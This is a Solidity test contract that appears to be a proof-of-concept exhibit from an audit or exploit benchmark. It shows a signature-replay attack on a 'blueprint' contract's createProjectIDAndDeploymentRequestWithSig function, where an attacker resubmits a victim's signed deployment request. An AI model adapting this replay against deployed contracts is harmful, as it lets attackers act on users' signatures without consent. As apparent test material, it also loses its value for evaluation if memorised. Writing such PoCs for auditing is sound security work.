// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("l01-victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pk, pid, proposal, url);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
        require(requestID != bytes32(0), "setup failed");

        vm.prank(attacker);
        bool replayed;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig) returns (bytes32) {
            replayed = true;
        } catch {
            replayed = false;
        }

        assertTrue(replayed, "WithSig replay did not succeed; counter-wrap collision absent");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
